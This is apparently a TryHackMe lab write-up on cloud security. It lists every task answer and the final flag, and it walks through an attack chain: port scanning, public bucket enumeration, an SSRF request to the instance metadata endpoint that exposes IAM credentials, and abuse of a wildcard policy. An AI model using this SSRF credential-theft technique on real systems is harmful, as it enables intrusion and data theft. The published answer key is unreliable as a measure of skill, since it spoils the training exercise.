# Cloud Security Fundamentals – TryHackMe

## Overview

This room introduces cloud security fundamentals and demonstrates how misconfigurations can be chained to compromise cloud resources.

The practical challenge covers port scanning, public bucket enumeration, Server-Side Request Forgery (SSRF), Instance Metadata Service (IMDS), IAM policy abuse, and data exfiltration.

## Learning Objectives

- Understand cloud service models: IaaS, PaaS, and SaaS.
- Understand the Shared Responsibility Model.
- Identify IAM roles and overly permissive policies.
- Recognize publicly exposed cloud storage.
- Understand cloud networking and lateral movement.
- Learn how SSRF can expose cloud instance credentials.
- Follow a cloud attack chain from reconnaissance to data exfiltration.

## Tasks and Answers

### Task 1 – Introduction

- No answer needed.

### Task 2 – Cloud Service and Deployment Models

| Question | Answer |
|---|---|
| Cloud virtual machine service model | `IaaS` |
| Who secures the physical datacentre and hardware? | `Provider` |

### Task 3 – Identity and Access Management (IAM)

| Question | Answer |
|---|---|
| IAM policy field that allows or denies access | `Effect` |
| Named bundle of permissions an identity can assume | `Role` |

### Task 4 – Cloud Storage and Data Exposure

| Question | Answer |
|---|---|
| What does `"Principal": "*"` make a bucket? | `Public` |
| Artifact that may contain the most sensitive data | `Backups` |

### Task 5 – Cloud Networking

| Question | Answer |
|---|---|
| CIDR notation that allows access from the entire Internet | `0.0.0.0/0` |
| Moving from one compromised instance to another | `Lateral movement` |

### Task 6 – Compute and Metadata Services

| Question | Answer |
|---|---|
| AWS and Azure Instance Metadata Service IP | `169.254.169.254` |
| IMDS version vulnerable to classic SSRF without a token | `IMDSv1` |

### Task 7 – Practical, Attacking a Cloud-Like Environment

| Question | Answer |
|---|---|
| ImageFetcher web application port | `8080` |
| Filename containing hints about the next target | `dev-notes.txt` |
| Wildcard IAM action providing full access | `storage:*` |
| Final flag | `THM{sh4r3d_r3sp0ns1b1l1ty_br0k3n}` |

### Task 8 – Conclusion

- No answer needed.

## Practical Attack Chain

The practical challenge demonstrates how several cloud misconfigurations can be combined into one attack.

### 1. Port Scanning

Identify exposed services on the target machine.

```bash
nmap -p- --min-rate 2000 -T4 MACHINE_IP
```

Relevant ports:

- `22` – SSH
- `8080` – ImageFetcher web application
- `9000` – Object storage service

### 2. Public Bucket Enumeration

List the available buckets:

```bash
curl http://MACHINE_IP:9000/
```

List the public bucket:

```bash
curl http://MACHINE_IP:9000/dev-assets/
```

Retrieve the hint file:

```bash
curl http://MACHINE_IP:9000/dev-assets/dev-notes.txt
```

The file reveals information about the ImageFetcher application, the IAM role, and the next steps.

### 3. SSRF and Metadata Service

The ImageFetcher application runs on port `8080` and exposes a URL-fetching feature.

The metadata endpoint can be accessed through the SSRF vulnerability:

```bash
curl "http://MACHINE_IP:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/web-app-role"
```

This exposes temporary credentials associated with the `web-app-role` IAM role.

### 4. Retrieve the IAM Policy

Use the simulated token obtained from the lab:

```bash
curl -H "X-Simulated-Token: YOUR_TOKEN" http://MACHINE_IP:9000/admin/policy.json
```

The policy contains an overly permissive action:

```json
{
  "Effect": "Allow",
  "Action": "storage:*",
  "Resource": "bucket/prod-secrets/*"
}
```

The wildcard in `storage:*` grants all available storage actions on the specified resource.

### 5. Retrieve the Flag

Access the protected bucket:

```bash
curl -H "X-Simulated-Token: YOUR_TOKEN" http://MACHINE_IP:9000/prod-secrets/flag.txt
```

Final flag:

```text
THM{sh4r3d_r3sp0ns1b1l1ty_br0k3n}
```

## Key Concepts

- **IaaS:** Infrastructure as a Service.
- **IAM:** Identity and Access Management.
- **Public Bucket:** Cloud storage accessible to unauthorized users.
- **SSRF:** Server-Side Request Forgery.
- **IMDS:** Instance Metadata Service.
- **IAM Role:** An identity with an assigned set of permissions.
- **Wildcard Permissions:** Broad permissions that can grant excessive access.
- **Lateral Movement:** Moving through an environment after gaining an initial foothold.
- **Data Exfiltration:** Unauthorized extraction of sensitive information.

## Security Takeaways

- Never expose sensitive storage buckets publicly.
- Apply the principle of least privilege to IAM policies.
- Avoid wildcard permissions such as `storage:*` unless strictly necessary.
- Restrict applications from accessing internal metadata endpoints.
- Require IMDSv2 where supported.
- Validate and restrict URLs accepted by server-side fetching features.
- Monitor cloud identities, permissions, and access to sensitive resources.

## Disclaimer

This write-up documents a TryHackMe educational lab. All techniques were discussed in the context of the authorized training environment.

## Room Link

https://tryhackme.com/room/cloudsecurityfundamentals
